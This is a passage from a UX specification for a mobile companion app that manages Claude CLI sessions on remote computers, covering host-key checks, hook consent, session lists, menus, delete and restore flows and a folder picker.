- Layout: C bottom sheet over the wizard (or the step body); M/E/L dialog ≤ 560; CH full screen. The fingerprint never
  truncates: it wraps in 4-character groups in monospace.
- Content: "Check that this is your computer", `SHA256:` fingerprint, "On the computer, run:" `ssh-keygen -lf
  /etc/ssh/ssh_host_ed25519_key.pub` with Copy. Buttons **Cancel** (initial focus) and **Trust and connect**.
- States: content only. Keyboard: initial focus Cancel; no Enter default on Trust.

**SC-06 · Computer identity changed · S · M1 · proto-system**
- Purpose: hard block on a changed host key. Stories: US-006, US-008.3.
- Brief §13 I4, §20. The "changed key" variant of wizard step 3, in the same frame, with no Skip and no jokes.
- Entry: any connect where the fake host key differs (script E.5).
- Layout: C full screen; M/E/L capped 560 centred, covers the panes; CH same, one scroller.
- Content: icon `shield` in `state.stopped` colour; title "This computer's identity changed"; old and new fingerprints;
  likely causes (reinstalled, the address now points to another machine, someone is intercepting); only action
  **Close**. Text link "How to replace the saved key" opens SC-38 at the "Identity" row (second confirmation there).
- States: content only. Keyboard: Esc = Close; no shortcut replaces the key.

**SC-07 · Computer check · S · M1 · proto-system**
- Purpose: prerequisites checklist. Stories: US-011, US-012, US-015, US-111/US-112 (M3 OS variants).
- Brief §13 I4, §20. Wizard step 5 of 7 ("Check-up"). Rows are 36 dp; the fix text sits behind each row's action or
  "Why?"; the explanatory paragraph is removed.
- Entry: after first successful sign-in; SC-38 "Run check".
- Layout: the wizard frame, one scroller, primary action pinned; C full screen; M capped; E/L capped card in main.
- Rows (each with status icon `pass` / `error` / `loading~spin` / `circle-slash` for skipped, the word, and one fix
  action): Reachable · Signed in with this phone's key · Shell found · `claude` command found (fix: "Set path",
  "Retry with login shell", "Install guide") · Version 2.4.1 is tested (or the version-drift icon, SC-68) · Session list
  works · Cards and alerts (hook) installed (fix: **Set up** → SC-08) · Operating system (Linux; macOS and Windows
  variants M3).
- States: loading (rows tick one by one, script E.7); error per row; offline (whole check disabled, "Connect first");
  content (all passed: **Continue**, which goes to step 6, or to Done when the hook is already installed).
- Keyboard: Tab through fix actions; initial focus on the first failed row or on **Continue**.

**SC-08 · Enable cards and alerts (hook consent) · Sh · M1 · proto-system**
- Purpose: consent to install, or uninstall, the hook. Stories: US-013, US-014, US-015 (update), US-016 (copy only).
- Brief §13 I4, §20. Wizard step 6 of 7 ("Approvals on your phone"). Consent wording is exact; the guide bubble is
  serious; Install and Not now both need an explicit tap.
- Entry: SC-07 row action; SC-38 "Cards and alerts".
- Layout: in the wizard it is the step body (one scroller, **Install** pinned); opened later from SC-38 it is a C bottom
  sheet (expands full height); M dialog; E/L side sheet with the diff full height; CH full screen.
- Content: what it does (3 bullets, the second and third behind "Why?" when the viewport is short); the exact file `~/.claude/settings.json`; a readable diff (+ lines green, − red,
  monospace); "A backup is saved as `settings.json.familiar-backup-2026-12-21`"; "If this phone is away, your computer
  asks as usual. It never waits for the phone longer than 2 s." (US-016 copy); **Install** (primary), **Not now**.
  Uninstall mode: "Remove cards and alerts from Studio desktop", restores the backup, **Remove**, **Cancel**.
- States: loading "Installing…"; error "Could not write settings.json: permission denied" + Retry; content.
- Keyboard: Esc = Not now (decline); initial focus on the diff region (scrollable, focusable).

**SC-37 · Computers · S · M1 · proto-sessions**
- Purpose: list of computers with status chips. Stories: US-007, US-009, US-100 (M2), US-125 (M2 list-detail).
- Brief §2, §11, §12. Entry: the sidebar footer / row-1 Computers icon (≥ 840 dp), the top app bar Computers icon or ⋮ ›
  Computers on the phone home, the View menu › Computers, route `#/computers`. There is no bottom bar or rail item. It
  opens in the **main** area.
- Layout: C full screen pushed from the home; M full screen; E/L list in main with SC-38 beside it (placeholder "Pick a
  computer"); TT list upper half. Single content scroller; no title block of its own beyond the 48 dp app bar.
- Row (44 / 60 dp): monogram avatar (accent colour, 24 dp) · name · route "LAN · studio.home.arpa" · status chip (§D.3
  connection chips, icon with the word from 840 dp) · "2 sessions · 1 needs you". Overflow menu in the app bar (all items
  with icons): **Settings** (SC-39), **Setup guide**, **Keyboard shortcuts** (SC-67). Primary: icon button **＋** Add
  computer (label from 840 dp).
- States: empty (first use) "No computers yet" + Add computer; loading std; offline: chips show last-known + age;
  content.
- Keyboard: arrows move selection, Enter opens, right-click/Shift+F10 opens row menu (Edit, Run check, Disconnect,
  Remove).

**SC-38 · Computer detail · S · M1 · proto-system**
- Purpose: one computer's settings and health. Stories: US-009, US-008 (M2), US-014, US-015, US-005.
- Entry: SC-37 row; SC-06 link; SC-66 chip tap.
- Layout: C full screen; M capped; E/L main beside SC-37. Settings-style page: the section headers are sticky inside the
  single scroller and every row has a leading icon (brief §22 Q, §23 R2).
- Sections: Status (chip, route, "Connected since 13:58", **Disconnect** / **Connect**) · Addresses (ordered list,
  drag handle or Move up/down buttons, any number, M2) · Identity (fingerprint, "Replace saved key…" behind a second
  confirm with fresh fingerprint compare) · This phone's key (line, Copy, "Remove this phone's key from the computer")
  · Cards and alerts (hook state: Installed v3 / Update available / Not installed / Declined; actions open SC-08) ·
  `claude` path and version · **Run check** (SC-07) · Appearance (name, accent) · **Remove computer** (SC-74).
- States: std; offline disables hook and key actions ("Connect to change this").

**SC-74 · Remove computer · Sh (dialog) · M1 · proto-system**
- Content: "Remove Studio desktop from this phone?"; checkbox (checked when connected, disabled when not) "Also remove
  this phone's key from the computer"; **Cancel** (initial focus), **Remove** (danger). Stories: US-009.

**SC-82 · Allow local network access · Sh · M3 · proto-system**
- Purpose: Android 17 local-network permission explainer. Stories: US-113.
- Entry: first connect to a LAN address when the fake OS level is set to 17 in the layout panel.
- Layout: C bottom sheet; M+ dialog. Buttons **Continue** (opens SC-73-style system permission dialog) and **Not now**
  (then Tailscale addresses still work; copy says so).

### A.2 Session lists and session management (familiar-vscode parity)

Relation **colours** stay dropped on mobile (brief §14.3): place is carried by the icon's **shape**. Every list, the session header and the Agents panel draw
the **session status icon** of §D.2 (DEC-165, the familiar-vscode matrix): colour = state, shape = where the session's folder lies against the current project of
its computer, forks with gaps. `relationOf()` still decides "Move to current project" and the parent-folder words. The "Bg bullet" column of the old §F.3 oracle
and the relation rows of §C.4 and §D.1 are superseded.

**SC-09 · Sessions · S · M1 · proto-sessions**
- Brief §1 (one blended home), §2 (sidebar), §5 A (density, View menu), §11 G4 (rows), §12 H (one header row), §13 I2
  (View menu), §14 J (no row background; its orange is superseded by DEC-165), §22 Q3 (section icons), §23 R2 (sticky sections), §15 K3 (row line 3).
  Renamed from "Inbox". There is no Inbox / Background / Archived segmented control and no tabs.
- Purpose: every session across computers in one list, "Needs you" first. Stories: US-017, US-018, US-100 (M2), US-095
  (M2 filters), US-096 (M2 group by), US-134 (list-detail), US-135 (badge), US-058 (catch-up banner), US-136.
- **Bookmarks control (owner feedback 2026-12-22, OF5)**: a fixed icon button **Bookmarks** (Material Symbols `bookmarks`) with a **muted count** of saved
  responses ("4"; no count at 0; accessible name "Bookmarks, 4 saved", else "Bookmarks"). It sits in the top chrome, never in the list: in the
  **header** next to New session on the compact home and in the drawer (before New session, Search and ⋮), in the **search row** after the field
  from 840 dp (the sidebar), and in the **collapsed rail** after Search. It opens SC-86 with ALL sessions (newest saved first, each row names its
  session); from the drawer it also closes the drawer. The View menu keeps its Bookmarks row. The chrome heights (48 dp header, 84 dp sidebar chrome) are
  unchanged. Search has no filter row, so it gets no "Bookmarked" chip.
- Entry: app start; the sidebar at ≥ 840 dp; the home screen below 840 dp; notification Open; Back from a session.
  Routes (brief §1): `#/inbox` → Sessions; `#/background` → Sessions with "Background only" on; `#/archived` → Sessions
  with Archived expanded and scrolled to; `#/projects` → Sessions grouped by Project; `#/search` → focuses the search
  field; `#/computers` and `#/settings/...` open in the main area.
- Chrome (brief §12, §13 I2, §5 A):
  - **Compact: exactly ONE 48 dp row** above the list: `[mark] [● All ▾] … [＋] [search] [⋮]` (brief §29: "＋" New
    session is a header icon button on the right; the FAB is removed). The mark is
    `media/activity.svg` inlined; the computer chip shows a status dot and the name with an ellipsis (dot only below
    360 dp) and offers "All computers" or one computer. **Search** is an icon: tapping it turns the same row into a
    search field with ← to close and the View icon at the field's end; Ctrl+K does the same. There is no separate
    "Sessions" title bar and no second header.
  - **From 840 dp (sidebar)**: row 1 (48 dp, aligned with the session app bar, brief §21 P2): mark + "Familiar" + computer
    chip + ＋ (New session) + collapse toggle (Ctrl+B); row 2 (36 dp): the search pill (Ctrl+K hint) + the View icon.
    Nothing else is fixed. A 32 dp footer status line shows only while a computer is not connected.
  - **⋮ / View menu** (`Fam.ui.menu`, about 8 rows, about 360 dp tall, each row with an icon per brief §22): `Group
    [Status | Project]` (segmented row) · `Background only` (switch) · ─ · Sort… (SC-52) · Groups… (SC-53) · Restore
    deleted session… (SC-57) · Refresh · ─ · Computers · Settings. It holds no computer list and no Needs you / Working
    filters, because the chip and the sections already do that.
  - **New session**: the "＋" header icon button at every size (brief §29, #50). There is no FAB and no
    `--fam-fab-clearance` (it is 0); exactly one New-session entry point per layout.
- Sections, collapsible, each with an icon, a count and a section ⋯ menu (28 dp header on compact, 32 dp from 840 dp;
  **sticky**, brief §23 R2): **Needs you** (`bell`/notifications, input yellow; oldest wait first) · **Working** (`sync`, running
  orange) · **Recent** (`history`; everything else not archived, newest activity first) · **Archived** (`archive`;
  collapsed by default, at the bottom; Unarchive all and the other batch actions are in its ⋯ menu) · **Not connected**
  (per offline computer, last-known state + age, rows dimmed to `fg.muted`, status icons keep colour).
  - Background sessions are listed inline in their state section with a single muted **`layers` icon** on the title line
    (accessible name "Background session"; brief §34 decision #61 replaces the "B" letter badge; no letter badges anywhere).
  - **Group by Project** = familiar-vscode's Projects view: one collapsible group per project folder (`root-folder` for
    the current project, `folder` otherwise, custom groups `layers`), sessions sorted by state then age, each group with
    its own ⋯ (New session here, Open folder…, plus the SC-59 batch items); Archived stays one collapsed group at the
    bottom. Bullets keep state colours (§A.2). No project avatar in Project grouping.
  - A session that needs you returns here even when archived (US-094.1); its status icon stays the archived grey (DEC-165).
  - With 2+ computers the computer chip filters the list; with 1 computer there is no computer filter (US-100.2).
- Row anatomy (**square rows**, radius 0, brief §26; 36 dp one line (`--fam-row-1`), 60 / 76 dp for 2 / 3 lines, 52 / 68 dp from
  840 dp): status icon (§D.2) · title (1 line, ellipsis, at most 2 lines at 200 % font) with one `layers` icon for background · trailing age in tabular numerals ("5m") ·
  line 2: state word (`--fam-status-input-text` for Needs you; coloured text for failed / interrupted / rewound; else
  `fg.muted`) · " · " project alias · computer monogram when 2+ computers · line 3 (optional): the pending ask in
  `--fam-fg` ("Wants to run: npm test") for Needs-you rows, else the current activity ("Bash npm test", plus "· 2 agents"
  while agents run, brief §15 K3). A session in bypass shows `lock_open` + "Bypass" on line 2 in `--fam-warning` text,
  and in its accessible name (brief §10).
  - **Needs-you rows have no background, no left bar and no Review button**: the yellow icon, the section and its word carry the meaning, and
    tapping the row opens the pending card (the row is the review action; the hero cards in main keep Review) (brief §11
    G4, §14.2).
  - A selected row has a `--fam-tint-accent` background (≤ 8 % alpha) and a square-cornered 3 px start accent bar. Rows have
    no avatar.
  - Tap = open SC-15. Long-press or right-click = SC-19. Row swipe actions: only the P-129 swipe of PARITY.md §12; no
    permanent boxed buttons on rows (brief §21 P1).
- Main empty state (≥ 840 dp, nothing selected): a centred hero "Pick a session", then up to 3 Needs-you cards with
  one-line asks and **Review** buttons, then a keyboard hint row (Ctrl+K search, Ctrl+N new, Ctrl+B sidebar).
- Layout: C the sidebar content full screen; M the same at full width (no rail); E/L permanent sidebar + main (SC-15 or
  the hero); TT (brief §34: the closed tabletop layout) the list in the lower half and the hero above it, both ending 24 dp above the fold;
  BK sidebar on the left screen, main on the right; CH the 40 dp row, no bottom bar. At 200 % font section labels may wrap; row titles take at most 2 lines.
- States: empty (first use) "No sessions yet" + **Start a session** (SC-14); empty (filter) "No session matches" + Clear
  filters; loading skeleton (after 300 ms, only when no cache); offline/reconnecting: cached list + a one-line banner
  (SC-66) and "Updated 13:58" (US-018); stale std; partial (one computer offline) Not connected section; content.
- Catch-up banner (SC-77) follows the one-banner-per-pane rule (§0.6).
- Keyboard: initial focus on the first row of Needs you (else first row); arrows move, Enter opens, Shift+F10 menu;
  Ctrl+K search, Ctrl+N new session, Ctrl+B sidebar, Ctrl+[ / Ctrl+] previous / next session (M2). Tap-top scrolls to the top
  (§0.6).

**SC-49 · Background · redirect to SC-09 · M2 parity · proto-sessions**
- Brief §1, §22 Q (b05 owns the redirect). Not a screen any more. `#/background` opens SC-09 with the View menu's
  **Background only** switch on, and background sessions are otherwise listed inline in their state section with the "B"
  badge. Stories: US-096, US-097, US-098, US-099, US-094; parity.
- What moved: familiar-vscode's Background batch actions (Stop all, Kill all, Remove all from Background, Archive all,
  Move all…) move into the **section ⋯ menus** and the project-group ⋯ menus of SC-09 (SC-59 content). Group by folder is
  SC-09's **Group › Project**; "Group in my own groups" is **Groups…** (SC-53). The Background-only filter replaces the
  old view; its "Open agent view in Terminal" item sits in the section ⋯ menu.
- Empty text when the filter is on and nothing matches: "No background session yet. Sessions you leave running show up
  here." (parity welcome text adapted).

**SC-50 · Archived · redirect to SC-09 · M2 parity · proto-sessions**
- Brief §1. Not a screen any more. `#/archived` opens SC-09 with the **Archived** section expanded and scrolled to.
  Purpose: quiet shelf. Stories: US-094; parity auto-archive after N days (`archiveAfterDays`, default 14; Later).
- Content in the Archived section: archived sessions; row subline adds "Archived automatically after 14 days" or "Archived
  by you". **Unarchive** (`inbox` / Material `unarchive`) is the row swipe action (P-129) and a menu item, not a
  permanent button. A session that needs you returns to Needs you even when archived (US-094.1).
- The Archived section's ⋯ menu (SC-59) holds Unarchive all and Remove all from Archived.
- States: empty "No archived session."; others std.

**SC-51 · Search sessions · inline field of SC-09 · M2 (titles) / M3 (transcripts) · proto-sessions**
- Brief §1, §12. Not a separate screen: search is the inline field in SC-09's chrome row (an icon that turns the row into
  a field on compact; the pill from 840 dp). `#/search` and Ctrl+K focus it. It filters the list in place, with the
  matched words highlighted.
- Purpose: parity Search view + US-095 filter + US-104 full text. Stories: US-095, US-104, US-047 fixtures.
- Entry: the search icon or pill on SC-09; Ctrl+K; `#/search`.
- Content: the field (initial focus, no length limit, DEC-150), a scope switch in the field's menu **Titles** (M2) /
  **Titles and messages** (M3, a sticky "Titles | Messages" switch above the results), results in the same sections as
  SC-09 (parity: search results start expanded), each hit row shows the matched snippet with the words highlighted
  (`account` icon for your prompt, `comment` for the reply, parity `views.js:336`). Case- and diacritics-insensitive; all
  words must match (parity).
- Actions: `clear-all` Clear search; Sort (SC-52); Expand all / Collapse all (section ⋯).
- States: empty (no query) recent searches; empty (no results) "No session contains "…""; loading "Searching 128
  sessions…"; offline searches cached titles only with a note; content.

**SC-52 · Sort sessions · Sh · M2 parity · proto-sessions**
- Content: radio list of the 6 `model.js` SORTS with mobile words: Name A → Z · Name Z → A · Last active, newest first
  · Last active, oldest first · Status: needs you first · Status, reversed. Applies to every list (parity "every
  section"). SC-09 ignores it for its "Needs you" section (always oldest wait first, US-017.3).
- Brief §13 I1, §22 Q. Opened from the View menu › Sort…. Layout: an anchored popover at every size (single choice with a
  checkmark, each row with an icon).

**SC-53 · Groups · Sh · M2 · proto-sessions**
- Brief §1, §13 I2. "Group by" is no longer a sheet: it is the segmented row **Status | Project** in the View menu of
  SC-09, and the computer is the header chip. This sheet is **Groups…**: the list of the user's own groups with Rename
  (SC-54), Delete (no confirm, Snackbar "Group deleted. Its 2 sessions are now ungrouped." with **Undo**, SC-75), Move
  up/down, **New group** (SC-54). [UNDECIDED in the brief: how custom groups show in the list. Until decided they appear
  as extra groups in Project grouping, with the `layers` icon.]
- Layout: C bottom sheet (content-heavy); M+ dialog. Each row has an icon.

**SC-54 · Rename (session, group, folder alias, new group) · Sh (dialog) · M2 · proto-sessions**
- Modes and copy: "Rename session" (runs `/rename`, US-093; empty refused "Enter a name"; no other rule: any length, any first character); "New group"; "Rename group"; "Rename alias" for a folder (US-048; with **Reset alias**
  secondary when aliased). Field prefilled and selected; **Save** / **Cancel**. No length limit (parity
  `cleanName`); control and bidi characters removed on save and the field shows "Removed 1 hidden character".
- States: saving "Renaming…" (session mode, ≤ 5 s simulated) → Snackbar "Renamed"; error "Not renamed: Studio desktop
  is not connected" + Retry.

**SC-19 · Session menu · Sh / menu · M1 (copy, archive, rename, move, end) / M2 (rest) · proto-sessions**
- Brief §13 I3, §22 Q. Uses `Fam.ui.menu` (§0.6) and keeps familiar-vscode's item set (parity), grouped compactly:
  frequent first, destructive last. Every item has its icon from `Fam.icons.forAction` (Open `go-to-file`, Rename `edit`,
  Archive `archive`, Unarchive `inbox`, Stop `debug-stop`, Kill `circle-slash`, Delete `trash`, Remove from Background
  `close`, Restore `discard`, Move `move`, Copy `copy`, Details `info`, Open in Terminal `terminal`).
- Entry: long-press or right-click a row (any list). In a session the same items stand in the app bar ⋮ itself, one flat
  list with no submenu (US-216, DEC-182).
- Layout: an anchored popover at every size (next to the row or the ⋯ button), max 280 dp wide; no title bar. On compact
  with no anchor, or when the menu exceeds 10 items, a bottom sheet with a header (status icon, title, state word, project ·
  computer).
- Items, grouped as in familiar-vscode `view/item/context` (groups separated by dividers); items not applicable to the
  session are **hidden**, except Remove and Move which show **disabled with the reason** (US-097.2, US-099.1):
  1. Open · **Open in Terminal** · **Rename session…** (SC-54) · Move to current project (only when outside/overlap) ·
     **Change directory…** (SC-12 in move mode → SC-20) · **Add directory…** (SC-12 add mode; off with its reason when the
     session is not running or is open elsewhere) · **Manage directory…** (SC-106) · **Compact conversation** (held while a
     turn runs) · **Restart** · **Dismiss background…** (SC-55, the 60 s Restore stays, D-09)
  2. Show recent output (SC-60, background only) · Move to group… (SC-78, custom mode) · Remove from group · Archive /
     Unarchive · Stop (running background)
  3. **Copy title** · **Copy session ID** · **Copy directory** (Snackbar "Copied"; the directory copy is marked sensitive,
     cleared after 60 s, US-019.2)
  4. Danger, last and red: Kill… (SC-58) · End session… (SC-58, US-029) · **Delete session…** (SC-56)
  6. Details: the tooltip content (§D.5) as a read-only list.
- States: offline — every item that needs the computer is disabled with "Needs a connection to Studio desktop"; Copy
  and Details stay enabled.
- Keyboard: arrows move, Enter activates, Esc closes, first item focused.

**SC-58 · Run-control confirm · Sh (dialog) · M1 (End session) / M2 (Kill, Kill all) · proto-sessions**
- Modes: **Kill** "Kill "Add rate limiter"? Its process ends now; the conversation is kept." · **End session** "End
  "…"? The session stops. Interrupt only stops the current turn." · **Kill all** "Kill 3 sessions in atlas-api? 1 of
  them is working: Fix flaky login test (running tests)." (parity: Kill All lists working ones in one confirmation).
  **Cancel** initial focus; destructive button `action.danger`.
- Stop (single) and Restart need no confirm (parity); they show a Snackbar "Stopped" / "Restarted on version 2.4.1".

**SC-55 · Remove from Background with 60 s Restore · Ov (snackbar) · M2 · proto-sessions**
- Behaviour (parity `concepts.md` "Remove from Background", US-097): the row hides at once; a persistent snackbar
  "Removed "Bump deps". It will be deleted from the list in 60 s." with **Restore** and a visible countdown "59 s"
  (text, updates each second; no animation). At 0 s the fake runs `claude rm` (activity log entry) and the snackbar
  says "Removed" for 4 s. Using the session anywhere in the app meanwhile (open, rename, move, restart, delete) cancels
  the removal and shows "Removal cancelled: you used this session". Several pending removals stack into one snackbar
  "3 removals pending · Restore all · Show".
- Not offered (disabled with reason) for a working session ("Stop it first") and for a session with its own worktree
  ("It has its own worktree; remove it from the computer").
- Snackbar placement: bottom, above the composer (no FAB exists, brief §29), 8 dp margin, ≤ 560 dp wide; it stays across
  navigation and layout switches; `role="status"`.

**SC-56 · Delete permanently (plan and confirm) · Sh · M2 · proto-sessions**
- Refusal state first: when a process runs anywhere — "Stop it first. "…" is running in the background." (or "is open
  in Visual Studio Code" / "is attached in a terminal") with **Stop** where possible.
- Plan state: title "Delete "Scratch: regex tester" permanently?"; the plan as a checklist of what moves to the trash
  on the computer (only existing items listed): transcript `~/.claude/projects/-home-dev-work-atlas-web/<id>.jsonl` ·
  session folder · background job folder · session environment · `file-history/<id>/` · `tasks/<id>/` → into
  `~/.claude/trash/familiar-20261221T070512Z/` with `manifest.json`. Note: "Your shared prompt history is not edited.
  Nothing is erased: you can restore it from Restore deleted session." Buttons **Cancel** (initial focus), **Delete**
  (danger). Group mode: "Delete 4 sessions?" with the per-session plan collapsed.
- Progress "Moving 5 items to the trash…" → Snackbar "Deleted. Restore from ⋮ › Restore deleted session…" (brief §13 I2).
- Layout: C bottom sheet full height; M+ dialog ≤ 560 with scrollable plan.

**SC-57 · Restore deleted session (trash) · S · M2 · proto-sessions**
- Entry: SC-09 View menu (⋮) › "Restore deleted session…" (parity view/title 9_trash; brief §13 I2).
- Content: list of trash entries per computer: title, folder, "Deleted 2026-12-18 09:12 +07:00", item count; tap →
  confirm sheet listing the items it puts back; **Restore**. After restore the session appears in its list (saved or
  background as before) and the row flashes the `focus.ring` outline once (no animation when reduced).
- States: empty "Trash is empty"; error "Could not read the trash manifest" (corrupt entry, shown disabled with reason);
  offline disabled; conflict "A session with this id exists again. Restore anyway as a copy is not possible; remove the
  newer one first." (fake case).

**SC-59 · Group and folder batch menu · Sh / menu · M2 parity · proto-sessions**
- Brief §1, §22 Q3. The menu is the **⋯ of a SC-09 section** (Needs you, Working, Recent, Archived) or of a **project
  group** (Project grouping); the batch actions of the old Background and Archived views live here. `Fam.ui.menu`, every
  item with an icon.
- Entry: the ⋯ on a section or group header of SC-09 (long-press also works), a custom group header, or the project
  folder in SC-11.
- Items (only those that make sense; each reports skipped ones with a count, parity): Stop all sessions · Kill all
  sessions… (SC-58) · Archive all sessions · Unarchive all sessions (Archived) · Move all to current project
  (outside/overlap groups) · Move all to folder… (SC-12 → SC-20 batch: at most 4 at a time) · Remove all from
  Background (SC-55 batch) · Remove all from Archived · Delete all sessions… (SC-56 group mode) · Rename alias… /
  Reset alias (folder) · Rename group… / Delete group (custom) · Copy folder.
- Result: Snackbar "Archived 3 sessions · skipped 1 that is working".

**SC-78 · Move to group · Sh · M2 · proto-sessions**
- Radio list of custom groups + "Ungrouped" + **New group…**. A **picker** (centred popup modal, brief §27), a check on the current group, one-line rows with icons.

**SC-60 · Recent output · S · M2 parity (`familiar.logs`) · proto-chat**
- Read-only monospace view of the background job's last 200 output lines (fake), ANSI stripped, **Copy**, **Open in
  Terminal**. Entry: session app bar ⋯ › Recent output (brief §7.3). C full screen; M+ side sheet; E/L support pane. Full-bleed
  like the terminal (no card border), one scroller. States: empty "No output yet"; loading; offline cached with stamp.

**SC-10 · Projects · redirect to SC-09 (Group by Project) · M1 · proto-sessions**
- Brief §1 (b04 owns the redirect and the project grouping provider). Not a screen any more: there is no Projects tab, bottom
  bar item or rail item. `#/projects` opens SC-09 with **Group › Project** on. Stories: US-044, US-046, US-048 (M2 pin
  and alias), US-125 (M2 list-detail).
- What moved into SC-09's Project grouping: one collapsible group per project folder (`root-folder` for the current
  project, `folder` otherwise), alias or basename, session count, each with its ⋯ menu (**New session here**, **Open
  folder…**, Pin / Unpin, Set as current project, Rename alias…, the SC-59 batch items). Tap a group's name row = SC-11 in
  main. **New session in folder…** = the header "＋" / View menu flow through SC-12 in pick mode → SC-14.
- The Pinned / Recent / With sessions / Browse… lists remain the content of SC-12 (folder picker) and SC-76.
- States: empty "No projects yet" + **Browse folders**; others std (as SC-09).

**SC-76 · Switch current project · Sh · M1 · proto-sessions**
- Purpose: change the current project (scopes New session, Files and "Move to current project"; never filters SC-09,
  UX-27). Stories: US-046.
- Content: per computer, radio list of recent and pinned projects + **Browse…**. Selecting closes the popover and shows
  Snackbar "Current project: Atlas API". A **picker** (centred popup modal, brief §27), a check on the current project, one-line rows with icons; reached from a
  project group's ⋯ › Set as current project, the new-session flow and Settings.

**SC-11 · Project detail · S · M1 · proto-sessions**
- Purpose: familiar-vscode's Projects view for one folder. Stories: US-044, US-030 (entry), US-059 (Files entry),
  parity (folder tree, Chat Panel node, Expand all / Collapse all, alias).
- Content: header (alias, full path, computer, **New session** primary, **Files** secondary, **Changes** (M2 SC-62),
  overflow: Rename alias…, Pin, Set as current project, Copy folder, folder batch actions SC-59) · session tree built
  like `buildProjectTree()`: a "In Visual Studio Code" node first when panel sessions exist (`comment-discussion`
  icon), then sessions at the root, then sub-folders compacted ("src/api") with their sessions. Expand all / Collapse
  all action.
- **Move (OF8)**: "Move to current project" and "Change directory…" are also in the session's ⋮ menu (same names, rules and reasons as the list's long-press menu).
  Behaviour note: when the session is **live**, Move sends `/cd <path>` to it (the turn is not interrupted; the transcript is re-resolved by session id after its
  `relocated` record); otherwise it stops, moves and resumes as in SC-20. The prototype keeps today's stop, move, resume flow.
- Brief §1: opens in **main** (E/L, beside the sidebar) or full screen (C, M), from a project group in SC-09. Single
  scroller; the "In Visual Studio Code" node and sub-folder rows are sticky parents (§0.6). Narrow project rows must not
  clip (brief §4, b04).
- Layout: C full screen; M full screen; E/L main beside the sidebar. Ctrl+N = new session here.
- States: empty "No session in this folder yet." + **New session** + **New session in folder…** (parity welcome);
  others std.

**SC-12 · Folder picker · S · M1 · proto-sessions**
- Purpose: browse the computer's folders; also used to pick a move target. Stories: US-044, US-045, US-047, US-099
  (move mode), US-067 (symlink).
- Modes: **pick** (title "Choose a folder", button "Use this folder"), **move** (title "Change directory", button
  "Move here") and, from owner feedback 2026-12-22 (OF8), **add** (title **"Add a directory to this session"**, button **Add directory**).
  A directory name with a control or invisible character is refused: "This directory name has invisible characters. Add it in
  the terminal if you trust it." (US-216.3).
- **Add mode** (lib `sessions-12`, `Fam.lib.sessions.folders`; parity: familiar-vscode 2.0 panel `familiar.addFolder`, planned): reached from the session's ⋮ ›
  **Add directory…**, params `{mode:'add', sessionId, computerId, path}`; it starts at the **session's folder** (where Add folder is off with "Already part of this
  session") and has no computer chip. The dock shows one line and the button: the line is "For this session only. Nothing is saved to settings." until
  something else applies. States: **picking**; **adding** (button "Adding…" with a spinner, ~1.2 s; for a folder outside the session's folder the line reads
  "Adding… answering the folder prompt with “Yes, for this session”"); **added** (snackbar "Added <name> for this session", back to the chat; the transcript
  gets a system row "Added <path> for this session", the record ⋮ › Details reads); **refused or lost** (the line shows the reason: "The session did not accept
  this folder. Try again." or "The connection was lost before the session answered.", the button is back on); **blocked** (root: "Choose a folder below the
  root"; an added or working folder: "Already part of this session"; not live, open elsewhere or offline: the reason of the menu row). Behaviour (public CLI
  docs): the app sends `/add-dir <absolute path>` to the live PTY; the CLI's "Add directory to workspace" prompt, shown for a folder outside the working
  folder, is answered with **"Yes, for this session"**; the app **never** picks the remember option and **never writes settings**; the folder lasts for the
  session only. The prototype asserts that settings and the session row are unchanged.
- Content: breadcrumb (each segment a button; CH collapses to "…/parent/current"), editable path field with completion,
  filter field ("Filter this folder", type-to-filter), hidden-files toggle, list: folders first (`folder`), files
  greyed (not selectable), symlinks marked `file-symlink-file` + "→ target", unreadable rows disabled with `lock` and
  "No permission to read". Fixed bottom button "Use this folder" (always visible above the IME).
  Sections above the browser when at the start: Pinned, Recent, With sessions (same as SC-10), fuzzy match across known
  projects when the filter has text (US-047).
- Layout: C full screen; M capped 720; E/L two-column browser (folders left, contents right) in a dialog-sized window
  720 × 80 % height; CH breadcrumb collapses.
- States: loading per folder; error "Folder no longer exists" + **Remove from list** / **Move its sessions…**; error
  "No permission to read"; empty "This folder is empty"; offline: disabled "Connect to browse"; content.
- Keyboard: initial focus filter field; Backspace (empty filter) = up one level; Enter = open; Ctrl+Enter = Use this
  folder.

**SC-20 · Move to folder: confirm and progress · Sh · M2 · proto-sessions**
- Purpose: move a session (or a group, batch) with `/cd`, keeping its id. Stories: US-099; parity `concepts.md` "Moving".
- States in order: **refused** (open in Visual Studio Code or attached in a terminal: reason + **Close**); **working**
  ("It is working. Move it when it is idle." + **Close**); **confirm** (source → target, "It is running. It will be
  stopped first, then moved. The session id stays the same." when idle with a process; **Cancel** initial focus,
  **Move**); **progress** ("Moving… waiting for the computer to list it in the new folder" with elapsed seconds, max
  20 s); **result** Moved (Snackbar "Moved to ~/work/atlas-api · same session") or Not moved ("Not listed in the new
  folder after 20 s" + **Retry**, **Open Terminal**) or Trust needed ("The new folder needs trust" → SC-13).
  Batch: "Move 4 sessions from 2 folders to ~/work/atlas-api? 1 is working and will be skipped." then "Moved 3 ·
  skipped 1".
- Layout: C bottom sheet; M+ dialog.

### A.3 Session (chat, terminal, files tab, cards)

**SC-15 · Session: Chat · S · M1 · proto-chat**
- Purpose: read and continue a session. Stories: US-020–US-024, US-026 (path links), US-027–US-029, US-031 (entry),
  US-049–US-053, US-129, US-134, US-135, US-136, US-025 (M2 images), US-130/US-133/US-137/US-138 (M2 panes, postures,
  drag), US-102 (M2 entry).
- Brief citations: §6 and §7 (view switch in the app bar), §11 G3 and G6, §15 K1-K7 (activity, header), §16 L
  (composer), §19 O3 (no chat banners), §21 P3-P4 (width, tabletop), §24 S1-S5 (transcript, quote, fork, scroll
  buttons). There are **no Chat / Terminal / Files tabs, pills or segmented control**.
- **R2 amendments to this screen (brief §25-§35; they win over any older bullet below)**:
  - Corners are 8 px; user bubbles, the composer box, popovers and chips are rounded boxes, list rows and accent bars are
    square (§26). Wherever a bullet below says "4 px", read 8 px.
  - App bar: 48 dp at every size, 40 dp at compact height (§35 #66, #70), not 44 dp.
  - Labels only from 840 dp (§33, #59): the mode name and the word "agents" in the composer, and any word beside an icon.
  - **Response actions** (§25 T5): under the last block of every **finished** assistant response, one 24 px row, icons only
    below 840 dp and no labels: **copy** (copies the response text; snackbar "Copied"), **bookmark** (toggle; filled when saved;
    listed in SC-86) and the **time** on the right (muted, local `hh:mm`). Shown on hover with a pointer, always on touch.
  - **Selection menu** (§25 T5, H-11, US-186): selecting text in a response shows a floating menu of three text actions, **Copy**, **Quote** and
